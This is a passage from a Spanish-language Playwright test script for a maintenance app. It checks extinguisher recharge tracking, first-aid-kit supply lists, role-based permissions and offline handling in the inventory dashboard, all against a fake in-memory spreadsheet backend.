    fake.crear(id, 'HVDEquipos', [['Equipo', 'Marca', 'DatosInteres'], ['Extintor CO2 2', 'Marca de prueba', ''], ['Extintor CO2 5', '', ''], ['Extintor C4', 'Otra marca', '']]);
    fake.crear(id, 'RecargasExtintores', [['Codigo', 'Equipo', 'FechaRecarga', 'Observacion', 'RegistradoPor', 'FechaRegistro'], ['REC-0001', 'Extintor multipropósito 3', '2026-02-10', '', 'Ana Prueba', '']]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      allOrdenes = [{ NumeroOrden: 'OT-1', Equipo: 'Extintor CO2 7', Estado: 'Cerrada', Title: 'Cambio de manguera' }];
      const lista = () => [...document.querySelectorAll('#hvdListaEquipos > div')].map(d => d.innerText.trim()).filter(x => /^Extintor/.test(x));
      hvdCambiarModo('seguridad'); await espera(400);
      const out = { lista: lista(), tipos: {} };
      for (const n of [1, 4, 8, 11, 15, 16, 18]) { await hvdSeleccionarEquipo('Extintor C' + n); out.tipos['C' + n] = document.getElementById('hvdTipoExtintor').value; }
      await hvdSeleccionarEquipo('Extintor C4');
      const tipo = document.getElementById('hvdTipoExtintor'); out.fijo = tipo.readOnly && document.querySelector('label[for="hvdTipoExtintor"]').textContent;
      await espera(200); out.campos = [...document.querySelectorAll('#hvdContenido .field label')].map(l => l.textContent).join();
      await hvdSeleccionarEquipo('Extintor CO2 2'); out.anterior = document.getElementById('hvdContenido').innerText; out.marca = document.getElementById('hvd_marca').value;
      await hvdSeleccionarEquipo('Arnés de cuerpo completo 1'); out.arnesSinTipo = !document.getElementById('hvdTipoExtintor');
      return out;
    });
    check('Hoja de Vida: extintores del C1 al C18, y los nombres anteriores solo si tienen ficha, recargas u órdenes',
      r.lista.slice(0, 18).join() === Array.from({ length: 18 }, (_, i) => 'Extintor C' + (i + 1)).join()
      && r.lista.slice(18).join('|').replace(/\s+/g, ' ') === 'Extintor CO2 2 Nombre anterior|Extintor CO2 7 Nombre anterior|Extintor multipropósito 3 Nombre anterior', r.lista);
    const ABC = 'ABC (multipropósito)';
    check('Hoja de Vida: la ficha de cada extintor dice su tipo (CO2 o ABC), sin poderlo cambiar por error, y no sale en los demás equipos',
      JSON.stringify(r.tipos) === JSON.stringify({ C1: 'CO2', C4: ABC, C8: ABC, C11: ABC, C15: 'CO2', C16: ABC, C18: 'CO2' }) && r.fijo === 'Tipo de extintor' && r.arnesSinTipo, r);
    const fila = fake.hoja(id, 'HVDEquipos').find(f => f[0] === 'Extintor C4');
    check('Hoja de Vida: la ficha del extintor solo lleva tipo, ubicación y recargas, y lo guardado con el nombre anterior se sigue viendo',
      r.campos === 'Tipo de extintor,Ubicación,Próxima recarga,Fecha de recarga,Observación (opcional)' && fila[1] === 'Otra marca' && r.marca === 'Marca de prueba' && /Este es un nombre anterior/.test(r.anterior) && !errs.length, [r.campos, fila, r.marca, errs]);
    await ctx.close();
  }

  // Ubicación y próxima recarga de los extintores: la lista pegada, la ficha, los avisos y las notificaciones (v276).
  {
    const abrir = async rol => {
      const fake = sheetsEnMemoria();
      const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
      await p.clock.setFixedTime(new Date('2030-06-10T15:00:00Z'));
      const id = await p.evaluate(rol => {
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = 'zipaquira'; operacionAutenticada = true; allOrdenes = [];
        window._chips = () => [...document.querySelectorAll('#hvdListaEquipos > div')].map(d => d.innerText.trim().replace(/\s+/g, ' ')).filter(x => /^Extintor C\d+ \D/.test(x)).join('|');
        window._espera = ms => new Promise(x => setTimeout(x, ms));
        return (GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId);
      }, rol);
      return { fake, ctx, p, errs, id };
    };

    const { fake, ctx, p, errs, id } = await abrir('admin');
    const lee = await p.evaluate(() => ['marzo 2027', 'Marzo27', 'Sep. 2026', 'SEPTIEMBRE DE 2026', '03/2027', '15/03/2027', '2027-03', '2027-03-01', '15 de marzo de 2027', 'en recarga', '13/2027', '31/02/2027', 'pronto', 'Piso 12', ''].map(t => _venceDeTexto(t).vence).join());
    check('Extintores: la próxima recarga se entiende escrita de varias formas, con día o solo el mes', lee === '2027-03,2027-03,2026-09,2026-09,2027-03,2027-03-15,2027-03,2027-03-01,2027-03-15,En recarga,,,,,', lee);
    const lista = await p.evaluate(() => ({
      buena: _extintoresDeTexto('C1; Piso 1; julio 2031\n\nExtintor c2\tCO2\tPiso 2\tAgosto31\nC03 ABC Cuarto - lado norte - 01/2031\nC4 en recarga\nC5 Piso 1 marzo 31\nC6; Piso 1; 9 de marzo de 2031'),
      malas: ['C19; Piso 1; julio 2031', 'Código; Piso; Vence', 'C1; Piso 1', 'C1; Piso 1; julio 2031\nC1; Piso 2; julio 2031', ' '].map(t => _extintoresDeTexto(t).error),
    }));
    check('Extintores: la lista pegada se lee con o sin tipo, y dice qué renglón está mal',
      JSON.stringify(lista.buena) === JSON.stringify({ cambios: { 'Extintor C1': { Ubicacion: 'Piso 1', Vence: '2031-07' }, 'Extintor C2': { Ubicacion: 'Piso 2', Vence: '2031-08' }, 'Extintor C3': { Ubicacion: 'Cuarto - lado norte', Vence: '2031-01' }, 'Extintor C4': { Vence: 'En recarga' }, 'Extintor C5': { Ubicacion: 'Piso 1', Vence: '2031-03' }, 'Extintor C6': { Ubicacion: 'Piso 1', Vence: '2031-03-09' } }, error: '' })
      && /No reconozco.*C19/.test(lista.malas[0]) && /No reconozco/.test(lista.malas[1]) && /Falta el mes/.test(lista.malas[2]) && /dos veces/.test(lista.malas[3]) && /Pega la lista/.test(lista.malas[4]), lista);

    await p.evaluate(async () => { hvdCambiarModo('seguridad'); await _espera(400); await hvdSeleccionarEquipo('Extintor C1'); cargarDatosExtintores(); });
    await p.waitForTimeout(600);
    await p.locator('.confirmar-ventana textarea').fill('C1; Piso 1; mayo 2030\nC2; Piso 1; junio 2030\nC3; Piso 2; julio 2030\nC4; Piso 3; En recarga\nC5 sin fecha');
    await p.locator('.confirmar-ventana [data-respuesta="si"]').click();
    const conError = await p.locator('.confirmar-error').textContent();
    await p.locator('.confirmar-ventana textarea').fill('C1; Piso 1; mayo 2030\nC2; Piso 1; junio 2030\nC3; Piso 2; julio 2030\nC4; Piso 3; En recarga');
    await p.locator('.confirmar-ventana [data-respuesta="si"]').click();
    await p.waitForFunction(() => document.getElementById('hvdUbicacionExtintor')?.value === 'Piso 1', null, { timeout: 5000 }).catch(() => {});
    await p.waitForTimeout(300);
    const r = await p.evaluate(async () => {
      const chip = () => document.querySelector('#hvdRecargas .hvd-recarga')?.textContent;
      const campos = () => [document.getElementById('hvdUbicacionExtintor').value, document.getElementById('hvdVenceExtintor').value].join(' / ');
      const out = { chips: _chips(), c1: [campos(), chip()] };
      await hvdSeleccionarEquipo('Extintor C4'); await _espera(150); out.c4 = [campos(), chip()];
      // Una recarga lo saca de "En recarga" y lo deja vigente por un año.
      const fecha = document.getElementById('hvdRecargaFecha'); fecha.value = '2030-06-08'; fecha.dispatchEvent(new Event('change', { bubbles: true }));
      out.toca = document.getElementById('hvdRecargaProxima').textContent;
      await agregarRecargaExtintor(); await _espera(200);
      out.recargado = [campos(), chip()]; out.chipsRecargado = _chips(); out.fila = [...document.querySelectorAll('#hvdRecargas tbody td')].slice(0, 2).map(x => x.textContent).join();
      // Registrar una vieja no la devuelve; y si se quita la buena, la próxima sale de la que queda.
      document.getElementById('hvdRecargaFecha').value = '2029-07-01'; await agregarRecargaExtintor(); await _espera(150); out.vieja = campos();
      window.confirmarAccion = async () => true; await eliminarRecargaExtintor((await _leerRecargasExtintores()).find(f => f.FechaRecarga === '2030-06-08').Codigo); await _espera(200); out.quitada = [campos(), chip()];
      document.getElementById('hvdRecargaFecha').value = '2030-06-08'; await agregarRecargaExtintor(); await _espera(200);
      // Y la ficha se corrige a mano; un vencimiento que no se entiende no se guarda.
      await hvdSeleccionarEquipo('Extintor C1'); await _espera(150);
      document.getElementById('hvdVenceExtintor').value = 'el otro año'; await hvdGuardarSpecs(); out.noEntiende = document.getElementById('hvdSpecsMsg').textContent.trim();
      document.getElementById('hvdUbicacionExtintor').value = 'Entrada'; document.getElementById('hvdVenceExtintor').value = '5/2031'; await hvdGuardarSpecs(); await _espera(250);
      out.corregido = [campos(), chip(), document.getElementById('hvdSpecsMsg').textContent.trim()]; out.chipsFinal = _chips();
      return out;
    });
    const filas = fake.hoja(id, 'DatosExtintores');
    check('Extintores: la lista pegada no se guarda si un renglón está mal, y al guardarla la lista avisa los vencidos, los próximos y los que están en recarga',
      /C5 sin fecha/.test(conError) && r.chips === 'Extintor C1 Recarga vencida|Extintor C2 Recarga pronto|Extintor C4 En recarga'
      && r.c1.join() === 'Piso 1 / mayo de 2030,Recarga vencida desde mayo de 2030' && r.c4.join() === 'Piso 3 / En recarga,En recarga', [conError, r]);
    check('Extintores: con la fecha de recarga se ve cuándo toca volver a recargar, a un año, y queda en la ficha',
      r.toca === 'Con esta fecha, toca volver a recargarlo el 08/06/2031.' && r.recargado.join() === 'Piso 3 / 08/06/2031,Próxima recarga: 08/06/2031' && r.fila === '08/06/2030,08/06/2031' && !/C4/.test(r.chipsRecargado), r);
    check('Extintores: una recarga vieja no devuelve la próxima, y quitar la que se registró por error sí la corrige',
      r.vieja === 'Piso 3 / 08/06/2031' && r.quitada.join() === 'Piso 3 / 01/07/2030,Recargar antes del 01/07/2030', r);
    check('Extintores: la ubicación y la próxima recarga se corrigen en la ficha, y quedan en la hoja de la sede',
      /escribe el mes y el año/.test(r.noEntiende) && r.corregido.join() === 'Entrada / mayo de 2031,Próxima recarga: mayo de 2031,Datos del extintor guardados.' && !fake.hoja(id, 'HVDEquipos').some(f => /Extintor/.test(f[0])) && r.chipsFinal === 'Extintor C2 Recarga pronto'
      && filas.length === 5 && filas.map(f => f.slice(0, 4).join()).join('|') === 'Equipo,Ubicacion,Vence,ActualizadoPor|Extintor C1,Entrada,2031-05,Ana Prueba|Extintor C2,Piso 1,2030-06,Ana Prueba|Extintor C3,Piso 2,2030-07,Ana Prueba|Extintor C4,Piso 3,2031-06-08,Ana Prueba' && !errs.length, [r, filas, errs]);
    // Las notificaciones: una por fecha, sin repetir, y la que se crea al pasar los días.
    const avisos = () => fake.hoja(id, 'Notificaciones').slice(1).map(f => f[2]);
    const alCargar = avisos();
    const n = await p.evaluate(async () => {
      await revisarRecargasExtintores(true); await actualizarBadgeNotificaciones(); const sinLeer = _notifBadgeEstado.texto;
      await toggleDropdownNotificaciones(); const v = document.getElementById('notificacionesPanelInterno').innerText; toggleDropdownNotificaciones();
      return { sinLeer, arriba: v.indexOf('C4') < v.indexOf('C2') && v.indexOf('C4') >= 0 };
    });
    const sinRepetir = avisos().length === alCargar.length;
    await p.clock.setFixedTime(new Date('2030-07-05T15:00:00Z'));
    const despues = await p.evaluate(async () => { await revisarRecargasExtintores(); await revisarRecargasExtintores(); return localStorage.getItem('extintoresRevisados_zipaquira'); });
    check('Extintores: al cargar la lista quedan las notificaciones de los vencidos y de los que vencen en 30 días, y no se repiten',
      alCargar.slice(0, 2).join('|') === 'Recarga vencida desde mayo de 2030: el extintor C1 (Piso 1). Hay que recargarlo ya.|Recarga próxima, en junio de 2030: el extintor C2 (Piso 1). Prográmala antes de que se venza.'
      && alCargar[2] === 'Recarga próxima, el 01/07/2030: el extintor C4 (Piso 3). Prográmala antes de que se venza.' && alCargar.length === 3 && sinRepetir && n.sinLeer === '3' && n.arriba, [alCargar, n]);
    check('Extintores: al pasar los días llegan solas las de los que se vencen y los que siguen',
      avisos().slice(3).join('|') === 'Recarga vencida desde junio de 2030: el extintor C2 (Piso 1). Hay que recargarlo ya.|Recarga próxima, en julio de 2030: el extintor C3 (Piso 2). Prográmala antes de que se venza.' && despues === '2030-07-05', [avisos(), despues]);
    const juntas = await p.evaluate(() => _avisosDeRecarga([1, 2, 3, 4, 5].map(k => ({ nombre: 'Extintor C' + k })),
      Object.fromEntries([1, 2, 3, 4, 5].map(k => ['Extintor C' + k, { vence: '2030-07', ubicacion: k === 4 ? '' : 'Piso ' + k }])), {}, new Set(['EXT|pronto|2030-07|C2'])));
    check('Extintores: los que vencen en la misma fecha van en una sola notificación, todos con su nombre y sin los ya avisados',
      juntas.length === 1 && juntas[0].ID === 'EXT|pronto|2030-07|C1,C3,C4,C5' && juntas[0].Mensaje === 'Recarga próxima, en julio de 2030: los extintores C1 (Piso 1), C3 (Piso 3), C4 y C5 (Piso 5). Prográmalas antes de que se venzan.', juntas);
    await ctx.close();

    const op = await abrir('operario');
    op.fake.crear(op.id, 'DatosExtintores', [['Equipo', 'Ubicacion', 'Vence', 'ActualizadoPor', 'FechaActualizacion'], ['Extintor C7', 'Piso 1', '2030-01', 'Ana Prueba', '']]);
    const o = await op.p.evaluate(async () => {
      hvdCambiarModo('seguridad'); await _espera(400); await hvdSeleccionarEquipo('Extintor C7'); await _espera(150);
      const u = document.getElementById('hvdUbicacionExtintor'), v = document.getElementById('hvdVenceExtintor');
      return { chips: _chips(), campos: [u.value, v.value, u.readOnly, v.readOnly].join(), boton: !!document.querySelector('.hvd-cargar-extintores') };
    });
    check('Extintores: un operario ve la ubicación y la próxima recarga, sin poder cambiarlas',
      o.chips === 'Extintor C7 Recarga vencida' && o.campos === 'Piso 1,enero de 2030,true,true' && !o.boton && !op.errs.length, [o, op.errs]);
    await op.ctx.close();
  }

  // Botiquines (con sus insumos) y camillas en la Hoja de Vida de Zipaquirá 1 (v277).
  {
    const abrir = async (rol, hojas = {}) => {
      const fake = sheetsEnMemoria();
      const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
      await p.clock.setFixedTime(new Date('2030-06-10T15:00:00Z'));
      const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
      Object.entries(hojas).forEach(([h, filas]) => fake.crear(id, h, filas));
      await p.evaluate(async rol => {
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = 'zipaquira'; operacionAutenticada = true; allOrdenes = []; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
        window._campos = () => [...document.querySelectorAll('#hvdContenido .field label')].map(l => l.textContent).join();
        window._tabla = () => [...document.querySelectorAll('#hvdInsumos tbody tr')].map(tr => [...tr.querySelectorAll('td')].slice(0, 3).map(td => td.querySelector('input')?.value ?? td.textContent).join('/')).join('|');
        window._cab = () => document.querySelector('#hvdInsumos .hvd-recargas-cab').textContent.replace(/\s+/g, ' ').trim();
        window._escribir = (n, ...valores) => document.querySelectorAll('#hvdInsumos tbody tr')[n].querySelectorAll('input').forEach((x, i) => { x.value = valores[i] || ''; });
        window._msg = () => document.getElementById('hvdSpecsMsg').textContent.trim();
        hvdCambiarModo('seguridad'); await new Promise(x => setTimeout(x, 400));
      }, rol);
      return { fake, ctx, p, errs, id };
    };
    // La hoja de vida ya existía sin la columna de ubicación, y otro botiquín ya tiene insumos.
    const { fake, ctx, p, errs, id } = await abrir('admin', { HVDEquipos: [['Equipo', 'Descripcion', 'Marca'], ['CA1', 'Compresor', 'X']],
      InsumosBotiquines: [['Equipo', '#', 'Insumo', 'Cantidad', 'Vence', 'ActualizadoPor', 'FechaActualizacion'], ['Botiquín 2', '1', 'Vendas', '4', '', 'Ana Prueba', '']] });
    const r = await p.evaluate(async () => {
      const out = {};
      await hvdSeleccionarEquipo('Botiquín 1'); out.campos = _campos(); out.vacio = _cab(); out.sinColumna = !_cacheEncabezadosHoja.HVDEquipos.includes('Ubicacion');
      agregarInsumoBotiquin(); agregarInsumoBotiquin(); agregarInsumoBotiquin();
      _escribir(0, 'Gasa estéril', '10', 'marzo 2032'); _escribir(1, '', '5', '');
      await hvdGuardarSpecs(); out.sinNombre = _msg();
      _escribir(1, 'Alcohol <b>', '1 frasco', 'pronto'); await hvdGuardarSpecs(); out.malaFecha = _msg();
      _escribir(1, 'Alcohol <b>', '1 frasco', '05/2030'); document.getElementById('hvd_ubicacion').value = 'Piso 1'; await hvdGuardarSpecs();
      out.guardado = [_msg(), _cab(), _tabla()];
      // Se vuelve a abrir, se quita uno y se cambia la cantidad del otro.
      await hvdSeleccionarEquipo('Camilla 3'); out.camilla = [_campos(), document.getElementById('hvdInsumos').innerHTML !== '', document.querySelector('#hvdContenido .btn-primary').textContent.trim()];
      await hvdSeleccionarEquipo('Botiquín 1'); out.reabierto = [document.getElementById('hvd_ubicacion').value, _tabla(), !!document.querySelector('#hvdInsumos input.insumo-vencido')];
      return out;
    });
    const antes = fake.hoja(id, 'InsumosBotiquines').map(f => f.slice(0, 6).join('/'));
    const r2 = await p.evaluate(async () => {
      document.querySelectorAll('#hvdInsumos .btn-del-row')[1].click();
      _escribir(0, 'Gasa estéril', '8', 'marzo de 2032'); await hvdGuardarSpecs(); const uno = [_msg(), _cab(), _tabla()];
      await hvdSeleccionarEquipo('CA1'); return uno;
    });
    const filas = fake.hoja(id, 'InsumosBotiquines').map(f => f.slice(0, 5).join('/'));
    const escritos = fake.peticiones.length;
    check('Botiquines: la ficha lleva ubicación, datos de interés y la lista de insumos, y avisa si a un renglón le falta el nombre o la fecha no se entiende',
      r.campos === 'Ubicación,Datos de interés' && /0 insumos/.test(r.vacio) && /sin el nombre/.test(r.sinNombre) && /En "Vence" de Alcohol/.test(r.malaFecha), r);
    check('Botiquines: los insumos se guardan con cantidad y vencimiento, se vuelven a ver al abrir y dice cuántos están vencidos',
      r.guardado.join() === 'Botiquín guardado.,INSUMOS DEL BOTIQUÍN 1 vencido 2 insumos,Gasa estéril/10/marzo de 2032|Alcohol <b>/1 frasco/mayo de 2030'
      && r.reabierto.join() === 'Piso 1,Gasa estéril/10/marzo de 2032|Alcohol <b>/1 frasco/mayo de 2030,true'
      && antes.join('|') === 'Equipo/#/Insumo/Cantidad/Vence/ActualizadoPor|Botiquín 2/1/Vendas/4//Ana Prueba|Botiquín 1/1/Gasa estéril/10/2032-03/Ana Prueba|Botiquín 1/2/Alcohol <b>/1 frasco/2030-05/Ana Prueba', [r, antes]);
    check('Botiquines: se quita un insumo y se cambia una cantidad sin tocar los del otro botiquín',
      r2.join() === 'Botiquín guardado.,INSUMOS DEL BOTIQUÍN 1 insumo,Gasa estéril/8/marzo de 2032' && filas.join('|') === 'Equipo/#/Insumo/Cantidad/Vence|Botiquín 2/1/Vendas/4/|Botiquín 1/1/Gasa estéril/8/2032-03', [r2, filas, escritos]);
    const hvd = fake.hoja(id, 'HVDEquipos');
    check('Camillas: ubicación, descripción y datos de interés; los demás equipos siguen sin ese campo y no se les toca nada',
      r.camilla[0] === 'Ubicación,Descripción,Datos de interés' && !r.camilla[1] && r.camilla[2] === 'Guardar especificaciones' && r.sinColumna // abrirla no agrega la columna: solo al guardar
      && hvd[1].slice(0, 3).join() === 'CA1,Compresor,X' && hvd[2][hvd[0].indexOf('Ubicacion')] === 'Piso 1'
      && await p.evaluate(() => !_camposSpecsParaEquipo('CA1').some(c => c.col === 'Ubicacion')) && !errs.length, [r.camilla, hvd, errs]);
    await ctx.close();

    const op = await abrir('operario', { InsumosBotiquines: [['Equipo', '#', 'Insumo', 'Cantidad', 'Vence'], ['Botiquín 3', '2', 'Curas', '20', ''], ['Botiquín 3', '1', 'Suero', '1', '2030-01']] });
    const o = await op.p.evaluate(async () => { await hvdSeleccionarEquipo('Botiquín 3'); const v = [_cab(), _tabla(), document.querySelectorAll('#hvdInsumos input, #hvdInsumos button').length]; await hvdSeleccionarEquipo('Botiquín 1'); return [...v, /todavía no tiene insumos/.test(document.getElementById('hvdInsumos').textContent)]; });
    check('Botiquines: un operario ve los insumos en orden, sin poder cambiarlos', o.join() === 'INSUMOS DEL BOTIQUÍN 1 vencido 2 insumos,Suero/1/enero de 2030|Curas/20/—,0,true' && !op.errs.length, [o, op.errs]);
    await op.ctx.close();
  }

  // Sin señal, el resumen del Inventario lo dice en cada cuadro en vez de quedarse en "Cargando…" (v278).
  {
    let sinSenal = true; const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': r => (sinSenal ? r.abort() : fake.route(r)) });
    const invId = await p.evaluate(() => INVENTARIO_SHEETS.zipaquira);
    const cuadros = () => p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId; inventarioOperacionActual = 'zipaquira';
      await invCargarDashboard();
      return { aviso: document.getElementById('invMsg').textContent.trim(), cuadros: ['invActividadReciente', 'invDestinoChart', 'invEquiposChart', 'invAlertas', 'invComprometidos'].map(id => document.getElementById(id).textContent.trim()) };
    });
    const sin = await cuadros();
    sinSenal = false;
    fake.crear(invId, 'Productos', [['Código', 'Nombre', 'Unidad', 'Grupo', 'Stock Mínimo', 'Fecha Creación', 'Precio Unitario', 'Tipo'], ['P1', 'Filtro', 'und', '', '1', '', '100', 'Repuestos']]);
    fake.crear(invId, 'Movimientos', [await p.evaluate(() => INV_MOVIMIENTOS_COLS)]);
    const con = await cuadros();
    sinSenal = true;
    const otra = await cuadros();
    check('Inventario sin señal: cada cuadro del resumen dice que no se pudo cargar, y arriba va el motivo', /Sin conexión/.test(sin.aviso) && sin.cuadros.every(t => t === 'No se pudo cargar'), sin);
    check('Inventario: al volver la señal los cuadros se llenan, y si se cae otra vez conservan lo que ya mostraban',
      !con.aviso && con.cuadros.every(t => t && !/Cargando|No se pudo/.test(t)) && otra.cuadros.join() === con.cuadros.join() && !errs.length, [con, otra, errs]);
    await ctx.close();
  }

  await b.close();
  srv.close();
  let ok = 0;
  for (const x of resultados) { console.log((x.ok ? 'PASS ' : 'FAIL ') + x.nombre + (x.ok ? '' : '  → ' + JSON.stringify(x.detalle))); if (x.ok) ok++; }
  console.log(`\n${ok}/${resultados.length} pruebas de la app OK`);
  process.exit(ok === resultados.length ? 0 : 1);
})();
